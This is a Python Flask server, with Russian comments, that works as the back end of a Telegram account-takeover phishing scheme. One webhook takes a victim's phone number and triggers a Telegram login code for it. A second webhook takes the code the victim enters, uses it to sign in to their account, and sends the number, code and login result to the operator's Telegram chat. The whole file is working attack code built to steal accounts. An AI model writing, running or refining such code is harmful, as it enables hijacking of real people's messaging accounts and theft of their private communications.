from flask import Flask, request, jsonify
import asyncio
import os
from aiogram import Bot
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError

app = Flask(__name__)

BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "ВСТАВЬТЕ_ТОКЕН")
CHAT_ID = int(os.environ.get("YOUR_CHAT_ID", "0"))
API_ID = int(os.environ.get("TG_API_ID", "0"))
API_HASH = os.environ.get("TG_API_HASH", "ВСТАВЬТЕ_API_HASH")

bot = Bot(token=BOT_TOKEN)

# Хранилище клиентов по номеру (для одного процесса)
clients = {}

@app.route('/', methods=['GET'])
def home():
    return "Server is running"

@app.route('/webhook/phone', methods=['POST'])
def phone():
    data = request.json or {}
    phone = data.get('victim_phone', '')
    if not phone:
        return jsonify({"error": "no phone"}), 400

    async def send_code():
        client = TelegramClient(f"session_{phone}", API_ID, API_HASH)
        await client.connect()
        if not await client.is_user_authorized():
            await client.send_code_request(phone)
        clients[phone] = client
        await bot.send_message(CHAT_ID, f"📱 Номер получен: {phone}\nКод отправлен.")

    try:
        asyncio.run(send_code())
    except Exception as e:
        asyncio.run(bot.send_message(CHAT_ID, f"Ошибка send_code: {e}"))
        return jsonify({"error": str(e)}), 500
    return jsonify({"status": "ok"})

@app.route('/webhook/code', methods=['POST'])
def code():
    data = request.json or {}
    code_val = data.get('code', '')
    if not code_val:
        return jsonify({"error": "no code"}), 400

    # Берём последний номер из хранилища
    if not clients:
        return jsonify({"error": "no phone registered"}), 400
    phone = list(clients.keys())[-1]
    client = clients[phone]

    async def sign_in():
        try:
            await client.sign_in(phone, code_val)
            await bot.send_message(CHAT_ID, f"✅ Вход выполнен для {phone}\nКод: {code_val}")
        except SessionPasswordNeededError:
            await bot.send_message(CHAT_ID, f"🔐 Для {phone} включён пароль (2FA). Код верный, нужен пароль.")
        except Exception as e:
            await bot.send_message(CHAT_ID, f"❌ Ошибка входа: {e}\nКод: {code_val}")

    try:
        asyncio.run(sign_in())
    except Exception as e:
        return jsonify({"error": str(e)}), 500
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
